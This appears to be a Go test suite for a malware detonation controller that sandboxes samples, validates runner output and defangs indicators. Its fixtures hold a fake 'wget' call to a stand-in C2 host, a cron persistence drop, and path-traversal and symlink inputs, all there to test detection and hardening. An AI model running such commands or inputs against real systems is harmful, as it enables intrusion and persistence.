package detonation

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/artifacts"
	"github.com/harperaa/gideon/v3/internal/detonation/agentreport"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestController_CompletedWithDrop(t *testing.T) {
	config := testConfig(t)
	dropped := "#!/bin/sh\necho second stage\n"
	c, tr := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
		sample, err := os.ReadFile(job.SamplePath)
		if err != nil {
			return err
		}
		info, err := os.Stat(job.SamplePath)
		if err != nil {
			return err
		}
		if string(sample) != script || info.Mode().Perm() != 0o400 || strings.HasPrefix(job.SamplePath, config.Artifacts.Directory) {
			return errors.New("the runner must get a read-only copy")
		}
		report, err := withDrop(job, "/etc/cron.d/x\x1b[2J", dropped)
		if err != nil {
			return err
		}
		report.Processes = []agentreport.Process{{PID: 2, PPID: 1, Command: "wget http://c2.example/a\n"}}
		report.Connections = []agentreport.Connection{{Protocol: "tcp", Address: "192.0.2.1", Port: 80, State: agentreport.StateAttempted}}
		return writeAgentReport(job, report)
	}})

	report, err := c.RunOne(testContext(t), hashOf(script), false)
	require.NoError(t, err)
	assert.Equal(t, StatusCompleted, report.Status, "%v", report.Errors)
	assert.Equal(t, VerdictSuspicious, report.Verdict)
	assert.Equal(t, []string{reasonNetwork, reasonExecutable, reasonPersistence}, report.VerdictReasons)
	assert.Equal(t, "fake", report.Runner)
	assert.Equal(t, "none", report.NetworkMode)
	assert.Equal(t, TriggerCLI, report.Trigger)
	assert.Equal(t, "text/x-shellscript", report.MimeType)
	assert.Equal(t, "192[.]0[.]2[.]1", report.ConnectionAttempts[0].Address)
	assert.Equal(t, "wget hxxp://c2[.]example/a\ufffd", report.Processes[0].Command)
	assert.NotContains(t, report.FilesWritten[0].Path, "\x1b")
	assert.Equal(t, []DroppedFile{{SHA256: hashOf(dropped), Size: int64(len(dropped)), MimeType: "text/x-shellscript", Stored: true}}, report.DroppedFiles)

	// The drop is an artifact now, with its own source and no execute bit.
	reader, err := artifacts.OpenReader(config.Artifacts.Directory)
	require.NoError(t, err)
	defer reader.Close()
	metadata, err := reader.Metadata(hashOf(dropped))
	require.NoError(t, err)
	assert.Equal(t, artifacts.SourceDetonationDrop, metadata.Observations[0].Source)
	assert.Equal(t, report.JobID, metadata.Observations[0].SessionID)
	info, err := os.Stat(filepath.Join(config.Artifacts.Directory, hashOf(dropped)))
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o400), info.Mode().Perm())

	require.Len(t, tr.named("Artifact captured"), 1)
	events := tr.named(EventMsg)
	require.Len(t, events, 1)
	event := events[0]
	assert.Equal(t, report.JobID, event.ID)
	require.NotNil(t, event.Artifact)
	assert.Equal(t, hashOf(script), event.Artifact.SHA256)
	assert.Equal(t, artifacts.SourceHTTPUpload, event.Artifact.Source)
	require.NotNil(t, event.Detonation)
	assert.Equal(t, StatusCompleted, event.Detonation.Status)
	assert.Equal(t, []string{hashOf(dropped)}, event.Detonation.DroppedSHA256)
	assert.Len(t, event.Detonation.Processes, 1)
	assert.Len(t, event.Detonation.FilesWritten, 1)
	assert.Len(t, event.Detonation.ConnectionAttempts, 1)

	reports, err := OpenReports(config.Reports)
	require.NoError(t, err)
	defer reports.Close()
	stored, err := reports.Read(hashOf(script))
	require.NoError(t, err)
	assert.Equal(t, report.JobID, stored.JobID)
	left, err := os.ReadDir(config.Output)
	require.NoError(t, err)
	assert.Empty(t, left, "the job directory is removed")
}

func TestController_SyntheticReport(t *testing.T) {
	c, _ := startController(t, testConfig(t), FakeRunner{})
	report, err := c.RunOne(testContext(t), hashOf(script), false)
	require.NoError(t, err)
	assert.Equal(t, StatusCompleted, report.Status)
	assert.Equal(t, VerdictNoIndicators, report.Verdict)
	assert.Contains(t, report.Errors[0], "executes nothing")
}

func TestController_InvalidOutput(t *testing.T) {
	secret := filepath.Join(t.TempDir(), "secret")
	require.NoError(t, os.WriteFile(secret, []byte("secret"), 0o600))

	for name, scriptFunc := range map[string]func(Job) error{
		"nothing": func(Job) error { return nil },
		"bad JSON": func(job Job) error {
			return os.WriteFile(filepath.Join(job.OutputDir, "report.json"), []byte(`{"schemaVersion":`), 0o600)
		},
		"huge report": func(job Job) error {
			return os.WriteFile(filepath.Join(job.OutputDir, "report.json"), make([]byte, agentreport.MaxReportBytes+1), 0o600)
		},
		"report of another sample": func(job Job) error {
			return writeAgentReport(job, agentReport(hashOf("other")))
		},
		"report is a link": func(job Job) error {
			return os.Symlink(secret, filepath.Join(job.OutputDir, "report.json"))
		},
		"report is a directory": func(job Job) error {
			return os.Mkdir(filepath.Join(job.OutputDir, "report.json"), 0o700)
		},
		"unexpected entry": func(job Job) error {
			return errors.Join(writeAgentReport(job, agentReport(job.SHA256)),
				os.WriteFile(filepath.Join(job.OutputDir, "extra"), nil, 0o600))
		},
		"files is a link": func(job Job) error {
			report, err := withDrop(job, "/tmp/a", "secret")
			if err != nil {
				return err
			}
			dir := filepath.Join(job.OutputDir, "files")
			return errors.Join(os.RemoveAll(dir), os.Symlink(filepath.Dir(secret), dir), writeAgentReport(job, report))
		},
		"collected file is a link": func(job Job) error {
			report, err := withDrop(job, "/tmp/a", "secret")
			if err != nil {
				return err
			}
			path := filepath.Join(job.OutputDir, "files", hashOf("secret"))
			return errors.Join(os.Remove(path), os.Symlink(secret, path), writeAgentReport(job, report))
		},
		"collected file has other content": func(job Job) error {
			report, err := withDrop(job, "/tmp/a", "expected")
			return errors.Join(err, writeDrop(job, hashOf("expected"), "different"), writeAgentReport(job, report))
		},
		"collected file is not in the report": func(job Job) error {
			return errors.Join(writeDrop(job, hashOf("x"), "x"), writeAgentReport(job, agentReport(job.SHA256)))
		},
		"collected file is missing": func(job Job) error {
			report, err := withDrop(job, "/tmp/a", "x")
			return errors.Join(err, os.RemoveAll(filepath.Join(job.OutputDir, "files")), writeAgentReport(job, report))
		},
		"file name is a path trick": func(job Job) error {
			report, err := withDrop(job, "/tmp/a", "x")
			return errors.Join(err, os.Rename(filepath.Join(job.OutputDir, "files", hashOf("x")),
				filepath.Join(job.OutputDir, "files", "..%2f..%2fx")), writeAgentReport(job, report))
		},
	} {
		t.Run(name, func(t *testing.T) {
			config := testConfig(t)
			config.MaxOutputBytes = 64 << 20
			c, tr := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error { return scriptFunc(job) }})
			report, err := c.RunOne(testContext(t), hashOf(script), false)
			require.NoError(t, err)
			assert.Equal(t, StatusInvalidOutput, report.Status, "%v", report.Errors)
			assert.Equal(t, VerdictInconclusive, report.Verdict)
			assert.NotEmpty(t, report.Errors)
			assert.Empty(t, report.DroppedFiles)
			assert.Empty(t, report.Processes)

			require.Len(t, tr.named(EventMsg), 1)
			assert.Empty(t, tr.named("Artifact captured"))
			hashes, err := c.quarantine.List()
			require.NoError(t, err)
			assert.Equal(t, []string{hashOf(script)}, hashes, "nothing of it is stored")
		})
	}
	data, err := os.ReadFile(secret)
	require.NoError(t, err)
	assert.Equal(t, "secret", string(data))
}

func TestController_RunnerFailures(t *testing.T) {
	block := func(ctx context.Context, _ Job) error {
		<-ctx.Done()
		return ctx.Err()
	}
	t.Run("error", func(t *testing.T) {
		c, _ := startController(t, testConfig(t), FakeRunner{Script: func(_ context.Context, job Job) error {
			// The output of a failed runner is not used.
			return errors.Join(writeAgentReport(job, agentReport(job.SHA256)), errors.New("no sandbox at http://192.0.2.1/"))
		}})
		report, err := c.RunOne(testContext(t), hashOf(script), false)
		require.NoError(t, err)
		assert.Equal(t, StatusFailed, report.Status)
		assert.Empty(t, report.Execution)
		assert.Contains(t, report.Errors[0], "hxxp://192[.]0[.]2[.]1/")
	})
	t.Run("panic", func(t *testing.T) {
		c, _ := startController(t, testConfig(t), FakeRunner{Script: func(context.Context, Job) error { panic("synthetic") }})
		report, err := c.RunOne(testContext(t), hashOf(script), false)
		require.NoError(t, err)
		assert.Equal(t, StatusFailed, report.Status)
	})
	t.Run("hard timeout", func(t *testing.T) {
		config := testConfig(t)
		config.grace = time.Millisecond
		c, _ := startController(t, config, FakeRunner{Script: block})
		report, err := c.RunOne(testContext(t), hashOf(script), false)
		require.NoError(t, err)
		assert.Equal(t, StatusTimedOut, report.Status)
		assert.True(t, report.TimedOut)
		assert.Equal(t, VerdictInconclusive, report.Verdict)
		assert.GreaterOrEqual(t, report.DurationSeconds, 1.0)
	})
	t.Run("hard timeout after a valid output", func(t *testing.T) {
		config := testConfig(t)
		config.grace = time.Millisecond
		c, _ := startController(t, config, FakeRunner{Script: func(ctx context.Context, job Job) error {
			return errors.Join(writeAgentReport(job, agentReport(job.SHA256)), block(ctx, job))
		}})
		report, err := c.RunOne(testContext(t), hashOf(script), false)
		require.NoError(t, err)
		assert.Equal(t, StatusTimedOut, report.Status)
		assert.Equal(t, agentreport.ExecutionStarted, report.Execution)
	})
	for name, fill := range map[string]func(dir string) error{
		"too many bytes": func(dir string) error {
			return os.WriteFile(filepath.Join(dir, "big"), make([]byte, 2<<20), 0o600)
		},
		"too many files": func(dir string) error {
			for range maxOutputEntries + 1 {
				if _, err := os.CreateTemp(dir, "f"); err != nil {
					return err
				}
			}
			return nil
		},
	} {
		t.Run(name, func(t *testing.T) {
			c, _ := startController(t, testConfig(t), FakeRunner{Script: func(ctx context.Context, job Job) error {
				return errors.Join(fill(job.OutputDir), block(ctx, job))
			}})
			report, err := c.RunOne(testContext(t), hashOf(script), false)
			require.NoError(t, err)
			assert.Equal(t, StatusFailed, report.Status)
			assert.Contains(t, report.Errors[0], "output limit")
		})
	}
}

func TestController_DeduplicatesAndForces(t *testing.T) {
	var runs atomic.Int32
	release := make(chan struct{})
	c, _ := startController(t, testConfig(t), FakeRunner{Script: func(ctx context.Context, job Job) error {
		runs.Add(1)
		select {
		case <-release:
		case <-ctx.Done():
		}
		return writeSyntheticReport(ctx, job)
	}})
	first, err := c.Submit(hashOf(script), TriggerAPI, false)
	require.NoError(t, err)
	second, err := c.Submit(hashOf(script), TriggerAPI, true)
	require.NoError(t, err)
	assert.Equal(t, first.ID, second.ID, "a waiting or running job is not repeated")
	close(release)
	require.Eventually(t, func() bool { return c.store.has(hashOf(script)) }, 30*time.Second, 5*time.Millisecond)
	require.Eventually(t, func() bool {
		state, _, _ := c.Lookup(hashOf(script))
		return state == nil
	}, 30*time.Second, 5*time.Millisecond)

	_, err = c.Submit(hashOf(script), TriggerAPI, false)
	require.ErrorIs(t, err, ErrAlreadyReported)
	assert.Equal(t, int32(1), runs.Load())
	report, err := c.RunOne(testContext(t), hashOf(script), true)
	require.NoError(t, err)
	assert.NotEqual(t, first.ID, report.JobID)
	assert.Equal(t, int32(2), runs.Load())
}

func TestController_LimitsConcurrency(t *testing.T) {
	contents := []string{"a", "b", "c", "d", "e"}
	config := testConfig(t, contents...)
	config.MaxConcurrent = 2
	var running, most atomic.Int32
	c, _ := startController(t, config, FakeRunner{Script: func(ctx context.Context, job Job) error {
		now := running.Add(1)
		defer running.Add(-1)
		for old := most.Load(); now > old && !most.CompareAndSwap(old, now); old = most.Load() {
		}
		time.Sleep(20 * time.Millisecond)
		return writeSyntheticReport(ctx, job)
	}})
	for _, content := range contents {
		_, err := c.Submit(hashOf(content), TriggerAPI, false)
		require.NoError(t, err)
	}
	require.Eventually(t, func() bool {
		for _, content := range contents {
			if !c.store.has(hashOf(content)) {
				return false
			}
		}
		return true
	}, 30*time.Second, 5*time.Millisecond)
	assert.LessOrEqual(t, most.Load(), int32(2))
}

func TestController_HourlyLimitSurvivesRestart(t *testing.T) {
	config := testConfig(t, "a", "b")
	config.MaxPerHour = 2
	c, _ := startController(t, config, FakeRunner{})
	for _, content := range []string{"a", "b"} {
		_, err := c.RunOne(testContext(t), hashOf(content), false)
		require.NoError(t, err)
	}
	c.Close()

	c, _ = startController(t, config, FakeRunner{})
	_, err := c.Submit(hashOf(script), TriggerAPI, false)
	require.ErrorIs(t, err, ErrHourlyLimit)
	var limit *LimitError
	require.ErrorAs(t, err, &limit)
	assert.Greater(t, limit.RetryAfter, 30*time.Minute)

	c.mu.Lock()
	c.now = func() time.Time { return time.Now().Add(2 * time.Hour) }
	c.mu.Unlock()
	_, err = c.Submit(hashOf(script), TriggerAPI, false)
	require.NoError(t, err)
}

func TestController_RefusesRequests(t *testing.T) {
	config := testConfig(t, "a")
	c, _ := startController(t, config, FakeRunner{})
	_, err := c.Submit("../../etc/passwd", TriggerAPI, false)
	require.ErrorIs(t, err, ErrInvalidHash)
	_, err = c.Submit(hashOf("unknown"), TriggerAPI, false)
	require.ErrorIs(t, err, artifacts.ErrNotFound)
	_, err = c.RunOne(testContext(t), hashOf("a"), false)
	require.NoError(t, err)
	c.Close()
	c.Close() // is safe to repeat
	_, err = c.Submit(hashOf(script), TriggerAPI, false)
	require.ErrorIs(t, err, ErrClosed)

	config.MaxReportsBytes = 1
	c, _ = startController(t, config, FakeRunner{})
	_, err = c.Submit(hashOf(script), TriggerAPI, false)
	require.ErrorIs(t, err, ErrStorageFull)
}

func TestController_QueueFull(t *testing.T) {
	var contents []string
	for i := range queueSize + 2 {
		contents = append(contents, strings.Repeat("x", i+1))
	}
	started := make(chan struct{}, 1)
	c, _ := startController(t, testConfig(t, contents...), FakeRunner{Script: func(ctx context.Context, _ Job) error {
		started <- struct{}{}
		<-ctx.Done()
		return ctx.Err()
	}})
	_, err := c.Submit(hashOf(contents[0]), TriggerAPI, false)
	require.NoError(t, err)
	<-started
	for _, content := range contents[1 : queueSize+1] {
		_, err := c.Submit(hashOf(content), TriggerAPI, false)
		require.NoError(t, err)
	}
	_, err = c.Submit(hashOf(contents[queueSize+1]), TriggerAPI, false)
	require.ErrorIs(t, err, ErrQueueFull)
}

func TestController_ShutdownLeavesNoReport(t *testing.T) {
	started := make(chan struct{})
	config := testConfig(t)
	c, tr := startController(t, config, FakeRunner{Script: func(ctx context.Context, _ Job) error {
		close(started)
		<-ctx.Done()
		return ctx.Err()
	}})
	result := make(chan error, 1)
	go func() {
		_, err := c.RunOne(context.Background(), hashOf(script), false)
		result <- err
	}()
	<-started
	c.Close()
	require.Error(t, <-result)
	assert.Empty(t, tr.named(EventMsg))
	assert.NoFileExists(t, filepath.Join(config.Reports, hashOf(script)+".json"))
	left, err := os.ReadDir(config.Output)
	require.NoError(t, err)
	assert.Empty(t, left)
}

func TestController_Auto(t *testing.T) {
	config := testConfig(t, "plain text", "#!/bin/sh\necho two\n", "#!/bin/sh\necho three\n")
	fromSandbox := "#!/bin/sh\necho dropped\n"
	capture(t, config.Artifacts.Directory, artifacts.SourceDetonationDrop, fromSandbox)
	config.Auto = AutoConfig{Enabled: true, MimeTypes: []string{"text/x-shellscript"}, MaxPerHour: 2}
	c, tr := startController(t, config, FakeRunner{})
	require.Eventually(t, func() bool { return len(tr.named(EventMsg)) == 2 }, 30*time.Second, 5*time.Millisecond)
	time.Sleep(50 * time.Millisecond) // a few more rounds
	assert.Len(t, tr.named(EventMsg), 2, "the hourly limit of auto mode holds")
	for _, event := range tr.named(EventMsg) {
		assert.Equal(t, TriggerAuto, event.Detonation.Trigger)
		assert.Equal(t, "text/x-shellscript", event.Artifact.MimeType)
		assert.NotEqual(t, hashOf(fromSandbox), event.Artifact.SHA256)
	}
	assert.False(t, c.wantsAuto(hashOf(fromSandbox)))
	assert.False(t, c.wantsAuto(hashOf("plain text")))

	// The operator can still ask for more.
	_, err := c.RunOne(testContext(t), hashOf(fromSandbox), false)
	require.NoError(t, err)
}

func TestStart_RefusesUnsafeSetups(t *testing.T) {
	for name, change := range map[string]func(*testing.T, *Config){
		"reports in the quarantine": func(_ *testing.T, c *Config) { c.Reports = filepath.Join(c.Artifacts.Directory, "reports") },
		"output in the quarantine":  func(_ *testing.T, c *Config) { c.Output = filepath.Join(c.Artifacts.Directory, "output") },
		"output in the reports":     func(_ *testing.T, c *Config) { c.Output = filepath.Join(c.Reports, "output") },
		"no quarantine":             func(_ *testing.T, c *Config) { c.Artifacts.Directory += "-missing" },
		"no timeout":                func(_ *testing.T, c *Config) { c.Timeout = 0 },
		"auto without a limit":      func(_ *testing.T, c *Config) { c.Auto = AutoConfig{Enabled: true, MimeTypes: []string{"a/b"}} },
		"open report directory": func(t *testing.T, c *Config) {
			require.NoError(t, os.Mkdir(c.Reports, 0o700))
			require.NoError(t, os.Chmod(c.Reports, 0o755))
		},
		"damaged history": func(t *testing.T, c *Config) {
			require.NoError(t, os.Mkdir(c.Reports, 0o700))
			require.NoError(t, os.WriteFile(filepath.Join(c.Reports, startsName), []byte("{"), 0o600))
		},
	} {
		t.Run(name, func(t *testing.T) {
			config := testConfig(t)
			change(t, &config)
			_, err := Start(config, FakeRunner{}, &recordingTracer{})
			require.Error(t, err)
			entries, err := os.ReadDir(filepath.Join(filepath.Dir(config.Output), "quarantine"))
			if err == nil {
				assert.Len(t, entries, 2, "nothing was created in the quarantine")
			}
		})
	}
}

func TestStart_OneControllerAndLeftovers(t *testing.T) {
	config := testConfig(t)
	left := filepath.Join(config.Output, jobDirPrefix+"left", "output")
	require.NoError(t, os.MkdirAll(left, 0o700))
	first, _ := startController(t, config, FakeRunner{})
	assert.NoDirExists(t, left)
	_, err := Start(config, FakeRunner{}, &recordingTracer{})
	require.ErrorContains(t, err, "another detonation controller")
	first.Close()
	startController(t, config, FakeRunner{})
}
